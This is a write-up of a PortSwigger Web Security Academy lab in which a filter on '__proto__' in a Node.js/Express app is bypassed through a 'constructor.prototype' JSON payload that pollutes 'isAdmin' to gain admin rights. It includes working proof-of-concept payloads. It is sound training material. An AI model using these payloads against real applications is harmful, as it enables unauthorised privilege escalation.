---
title: "Bypassing Filters for Server-Side Prototype Pollution | PortSwigger"
description: >-
  Bypassing Filters for Server-Side Prototype Pollution notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: code-branch
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Bypassing Filters for Server-Side Prototype Pollution

### Bypassing Flawed Input Filters for Server-side Prototype Pollution

{% embed URL="https://portswigger.net/web-security/prototype-pollution/server-side/lab-bypassing-flawed-input-filters-for-server-side-prototype-pollution" %}

#### Lab Context

* Application **Node.js / Express**.
* Vulnerable to ** server-side pollution prototype** because it ** merges** (merged) user-controlled data into a JavaScript server-side object.
* Objective:
1. Find a **source** pollution allowing to add properties to `Object.prototype`.
2. Find a **gadget property** for **elevate privileges**.
3. Go to the admin panel and delete user **carlos**.
* Credentials: `wiener:peter`

<figure><img src="../../.gitbook/assets/{94E65A9B-DA6C-4AAE-840C-D0130BFCB008}.png" alt=""><figcaption></figcaption></figure>

#### Observed Point of Entry

A form allows you to change the address**. The request sends a JSON similar to:

```json
{
  "address_line_1": "Wiener HQ",
  "address_line_2": "One Wiener Way",
  "city": "Wienerville",
  "postcode": "BU1 1RP",
  "country": "UK",
  "sessionId": "RjHfZpyF4P9ySwtNTEcrHi3fzDf7lj7b"
}
```

The answer indicates a status of the type:

* `isAdmin: false`

<figure><img src="../../.gitbook/assets/{F52C0025-3286-4532-83FD-19EAF785DCD4}.png" alt=""><figcaption></figcaption></figure>

#### Problem: Filter on `__proto__`

The app **locks the `__proto__` key, which prevents direct pollution via this property.

{% embed URL="https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Prototype%20Pollution#prototype-pollution-via-json-input" %}

#### Filter Bypass: `constructor.prototype` Path

Instead of using `__proto__`, use:

* `constructor` → `prototype`

Test Payload (Proof of Concept):

```json
{
    "constructor": {
        "prototype": {
            "foo": "bar",
            "json spaces": 10
        }
    }
}
```

This payload is accepted, which confirms that the filter is bypassable

#### Escalation: `isAdmin` Pollution

`foo` is replaced by a useful lab property, here `isAdmin`:

```json
"constructor": {
        "prototype": {
            "isAdmin": "true",
            "json spaces": 10
        }
}
```

The server accepts, and the app-side status changes: **we become admin**

<figure><img src="../../.gitbook/assets/image (90).png" alt=""><figcaption></figcaption></figure>

#### Result Achieved

* Filter contouring on `__proto__` via `constructor.prototype`.
* Added a global property (`Object.prototype.isAdmin = "true"`).
* The application then treats the user as **admin**.

<figure><img src="../../.gitbook/assets/{C8EDA161-637F-45A9-BA7E-1CDEDBDAA974}.png" alt=""><figcaption></figcaption></figure>
